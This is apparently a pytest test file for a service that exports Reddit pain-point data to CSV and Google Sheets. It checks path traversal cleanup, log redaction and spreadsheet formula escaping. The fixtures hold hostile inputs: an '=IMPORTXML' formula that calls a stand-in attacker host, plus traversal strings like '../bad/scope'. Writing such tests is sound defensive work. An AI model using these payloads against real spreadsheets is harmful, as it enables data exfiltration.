import csv
import json
import re
from unittest.mock import AsyncMock, MagicMock, patch

from export_sheets import ExportService, _safe_worksheet_name


async def test_export_service_writes_csv_and_returns_warning_when_sheets_fails(tmp_path):
    db = AsyncMock()
    db.list_export_rows.return_value = [
        {
            "created_at": "2026-02-24T00:00:00",
            "subreddit": "python",
            "post_id": "abc",
            "title": "Need better sync",
            "summary": "Summary",
            "pain_level": 8,
            "willingness_to_pay": 9,
            "niche_category": "DevOps",
            "category": "complaint",
            "severity": "high",
            "triage_status": "new",
            "deep_dive_status": "not_requested",
            "deep_dive_summary": "",
            "url": "https://reddit.com/abc",
        }
    ]

    service = ExportService(
        db=db,
        reports_dir=str(tmp_path),
        min_wtp=8,
        sheets_credentials_json="{\"invalid\": true}",
        sheets_spreadsheet_id="sheet-id",
    )

    result = await service.export(subreddit="python")

    assert result.row_count == 1
    assert result.csv_path.endswith(".csv")
    assert re.search(r"export_python_\d{8}_\d{6}_\d{6}\.csv$", result.csv_path)
    assert result.warning is not None
    assert result.sheet_url is None


async def test_export_keeps_sheet_provider_details_out_of_messages_and_logs(tmp_path, caplog):
    db = AsyncMock()
    db.list_export_rows.return_value = []
    service = ExportService(db=db, reports_dir=str(tmp_path), min_wtp=8, sheets_credentials_json="{}", sheets_spreadsheet_id="sheet-id")
    with patch.object(service, "_upsert_google_sheet", side_effect=RuntimeError("private provider details")):
        result = await service.export(subreddit="python")
    assert result.warning and "Google Sheets export failed" in result.warning
    assert "private provider details" not in result.warning + caplog.text


async def test_export_service_works_without_sheets_config(tmp_path):
    db = AsyncMock()
    db.list_export_rows.return_value = []

    service = ExportService(
        db=db,
        reports_dir=str(tmp_path),
        min_wtp=8,
    )

    result = await service.export(subreddit=None)
    assert result.row_count == 0
    assert result.warning is None
    assert result.sheet_url is None


async def test_export_service_sanitizes_scope_filename(tmp_path):
    db = AsyncMock()
    db.list_export_rows.return_value = []
    service = ExportService(db=db, reports_dir=str(tmp_path), min_wtp=8)

    result = await service.export(subreddit="../bad/scope")

    assert result.csv_path.startswith(str(tmp_path))
    assert ".." not in result.csv_path.replace(str(tmp_path), "")
    assert "bad_scope" in result.csv_path


def test_safe_worksheet_name_sanitizes_scope_and_prefix():
    name = _safe_worksheet_name("../bad prefix", "../bad/scope?*[]")

    assert name == "bad_prefix_bad_scope"
    assert len(_safe_worksheet_name("p" * 120, "s" * 120)) <= 100


async def test_export_service_escapes_spreadsheet_formulas_in_csv(tmp_path):
    db = AsyncMock()
    db.list_export_rows.return_value = [
        {
            "created_at": "2026-02-24T00:00:00",
            "subreddit": "python",
            "source": "reddit",
            "post_id": "abc",
            "title": "=IMPORTXML(\"https://attacker.example\")",
            "summary": "  @SUM(1,1)",
            "pain_level": "=1+1",
            "willingness_to_pay": "+1",
            "niche_category": "+Finance",
            "competitor_tags": "[]",
            "category": "complaint",
            "severity": "high",
            "opportunity_score": "-2",
            "triage_status": "new",
            "deep_dive_status": "not_requested",
            "deep_dive_summary": "-cmd",
            "url": "https://reddit.com/abc",
        }
    ]
    service = ExportService(db=db, reports_dir=str(tmp_path), min_wtp=8)

    result = await service.export()

    with open(result.csv_path, newline="", encoding="utf-8") as handle:
        row = next(csv.DictReader(handle))
    assert row["title"].startswith("'=")
    assert row["summary"].startswith("'  @")
    assert row["pain_level"].startswith("'=")
    assert row["willingness_to_pay"].startswith("'+")
    assert row["niche_category"].startswith("'+")
    assert row["opportunity_score"].startswith("'-")
    assert row["deep_dive_summary"].startswith("'-")


async def test_export_service_includes_promotion_gate_columns(tmp_path):
    db = AsyncMock()
    db.list_export_rows.return_value = [
        {
            "created_at": "2026-02-24T00:00:00",
            "subreddit": "startups",
            "source": "reddit",
            "post_id": "founder_noise",
            "title": "Launching my SaaS",
            "summary": "No exact evidence",
            "pain_level": 10,
            "willingness_to_pay": 10,
            "opportunity_score": 35.0,
            "niche_category": "Compliance",
            "competitor_tags": "[]",
            "category": "complaint",
            "severity": "high",
            "analysis_payload_json": json.dumps(
                {
                    "promotion_eligible": False,
                    "evidence_rejection_reason": "insufficient_first_hand_evidence",
                    "hard_negative_type": "founder_pitch",
                    "verified_evidence": [{"quote": "No exact evidence", "match_type": "none"}],
                }
            ),
            "triage_status": "new",
            "deep_dive_status": "not_requested",
            "deep_dive_summary": "",
            "url": "https://reddit.com/founder_noise",
        }
    ]
    service = ExportService(db=db, reports_dir=str(tmp_path), min_wtp=8)

    result = await service.export()

    with open(result.csv_path, newline="", encoding="utf-8") as handle:
        row = next(csv.DictReader(handle))
    assert row["opportunity_score"] == "35.0"
    assert row["promotion_eligible"] == "False"
    assert row["evidence_rejection_reason"] == "insufficient_first_hand_evidence"
    assert row["hard_negative_type"] == "founder_pitch"
    assert row["verified_evidence_count"] == "0"


async def test_export_service_cleans_tmp_file_on_atomic_replace_error(tmp_path, monkeypatch):
    db = AsyncMock()
    db.list_export_rows.return_value = [
        {
            "created_at": "2026-02-24T00:00:00",
            "subreddit": "python",
            "source": "reddit",
            "post_id": "abc",
            "title": "Need better sync",
            "summary": "Summary",
            "pain_level": 8,
            "willingness_to_pay": 9,
            "niche_category": "DevOps",
            "competitor_tags": "[]",
            "category": "complaint",
            "severity": "high",
            "triage_status": "new",
            "deep_dive_status": "not_requested",
            "deep_dive_summary": "",
            "url": "https://reddit.com/abc",
        }
    ]
    service = ExportService(db=db, reports_dir=str(tmp_path), min_wtp=8)

    def fail_replace(src, dst):
        raise OSError("replace failed")

    monkeypatch.setattr("export_sheets.os.replace", fail_replace)

    try:
        await service.export()
    except OSError as exc:
        assert "replace failed" in str(exc)
    else:
        raise AssertionError("Expected export to propagate atomic replace failure")

    assert list(tmp_path.glob("*.tmp")) == []
    assert list(tmp_path.glob("*.csv")) == []


async def test_export_service_returns_sheet_url_on_success(tmp_path):
    """Happy path: _upsert_google_sheet runs in asyncio.to_thread and returns URL."""
    db = AsyncMock()
    db.list_export_rows.return_value = [
        {
            "created_at": "2026-02-24T00:00:00",
            "subreddit": "python",
            "post_id": "xyz",
            "title": "Pain point title",
            "summary": "Some summary",
            "pain_level": 9,
            "willingness_to_pay": 10,
            "niche_category": "SaaS",
            "source": "reddit",
            "competitor_tags": "[]",
            "category": "complaint",
            "severity": "high",
            "triage_status": "new",
            "deep_dive_status": "not_requested",
            "deep_dive_summary": "",
            "url": "https://reddit.com/xyz",
        }
    ]

    expected_url = "https://docs.google.com/spreadsheets/d/sheet-id-123"

    service = ExportService(
        db=db,
        reports_dir=str(tmp_path),
        min_wtp=8,
        sheets_credentials_json='{"type": "service_account"}',
        sheets_spreadsheet_id="sheet-id-123",
    )

    # Patch asyncio.to_thread so _upsert_google_sheet is never actually invoked,
    # and verify the awaitable path is used (non-blocking).
    with patch("export_sheets.asyncio.to_thread", new_callable=AsyncMock) as mock_to_thread:
        mock_to_thread.return_value = expected_url
        result = await service.export(subreddit="python")

    assert result.sheet_url == expected_url
    assert result.warning is None
    assert result.row_count == 1
    # Confirm to_thread was called with the sync method (not a direct call)
    mock_to_thread.assert_called_once()
    call_args = mock_to_thread.call_args
    assert call_args.args[0] == service._upsert_google_sheet


async def test_upsert_google_sheet_is_sync_method(tmp_path):
    """_upsert_google_sheet must remain a regular (non-async) method."""
    import asyncio as _asyncio

    db = MagicMock()
    service = ExportService(
        db=db,
        reports_dir=str(tmp_path),
        min_wtp=8,
    )
    assert not _asyncio.iscoroutinefunction(service._upsert_google_sheet), (
        "_upsert_google_sheet must stay synchronous"
    )


def test_upsert_google_sheet_escapes_spreadsheet_formulas(tmp_path):
    db = MagicMock()
    service = ExportService(
        db=db,
        reports_dir=str(tmp_path),
        min_wtp=8,
        sheets_credentials_json='{"type": "service_account"}',
        sheets_spreadsheet_id="sheet-id",
    )
    worksheet = MagicMock()
    spreadsheet = MagicMock()
    spreadsheet.worksheet.return_value = worksheet
    client = MagicMock()
    client.open_by_key.return_value = spreadsheet
    fake_gspread = MagicMock()
    fake_gspread.WorksheetNotFound = RuntimeError
    fake_gspread.service_account_from_dict.return_value = client

    with patch("export_sheets.gspread", fake_gspread):
        service._upsert_google_sheet(
            rows=[
                {
                    "created_at": "2026-02-24T00:00:00",
                    "subreddit": "python",
                    "source": "reddit",
                    "post_id": "abc",
                    "title": "=IMPORTXML(\"https://attacker.example\")",
                    "summary": "@SUM(1,1)",
                    "pain_level": 8,
                    "willingness_to_pay": 9,
                    "niche_category": "-Finance",
                    "competitor_tags": "[]",
                    "category": "complaint",
                    "severity": "high",
                    "triage_status": "new",
                    "deep_dive_status": "not_requested",
                    "deep_dive_summary": "+cmd",
                    "url": "https://reddit.com/abc",
                }
            ],
            headers=[
                "created_at",
                "subreddit",
                "source",
                "post_id",
                "title",
                "summary",
                "pain_level",
                "willingness_to_pay",
                "niche_category",
                "competitor_tags",
                "category",
                "severity",
                "opportunity_score",
                "promotion_eligible",
                "evidence_rejection_reason",
                "hard_negative_type",
                "verified_evidence_count",
                "triage_status",
                "deep_dive_status",
                "deep_dive_summary",
                "url",
            ],
            subreddit=None,
        )

    values = worksheet.update.call_args.args[1]
    header_row = values[0]
    data_row = values[1]
    assert data_row[header_row.index("title")].startswith("'=")
    assert data_row[header_row.index("summary")].startswith("'@")
    assert data_row[header_row.index("niche_category")].startswith("'-")
    assert data_row[header_row.index("deep_dive_summary")].startswith("'+")


def test_upsert_google_sheet_uses_safe_worksheet_name(tmp_path):
    db = MagicMock()
    service = ExportService(
        db=db,
        reports_dir=str(tmp_path),
        min_wtp=8,
        sheets_credentials_json='{"type": "service_account"}',
        sheets_spreadsheet_id="sheet-id",
        sheets_worksheet_prefix="../bad prefix",
    )
    worksheet = MagicMock()
    spreadsheet = MagicMock()
    spreadsheet.worksheet.return_value = worksheet
    client = MagicMock()
    client.open_by_key.return_value = spreadsheet
    fake_gspread = MagicMock()
    fake_gspread.WorksheetNotFound = RuntimeError
    fake_gspread.service_account_from_dict.return_value = client

    with patch("export_sheets.gspread", fake_gspread):
        service._upsert_google_sheet(
            rows=[],
            headers=["created_at"],
            subreddit="../bad/scope?*[]",
        )

    spreadsheet.worksheet.assert_called_once_with("bad_prefix_bad_scope")
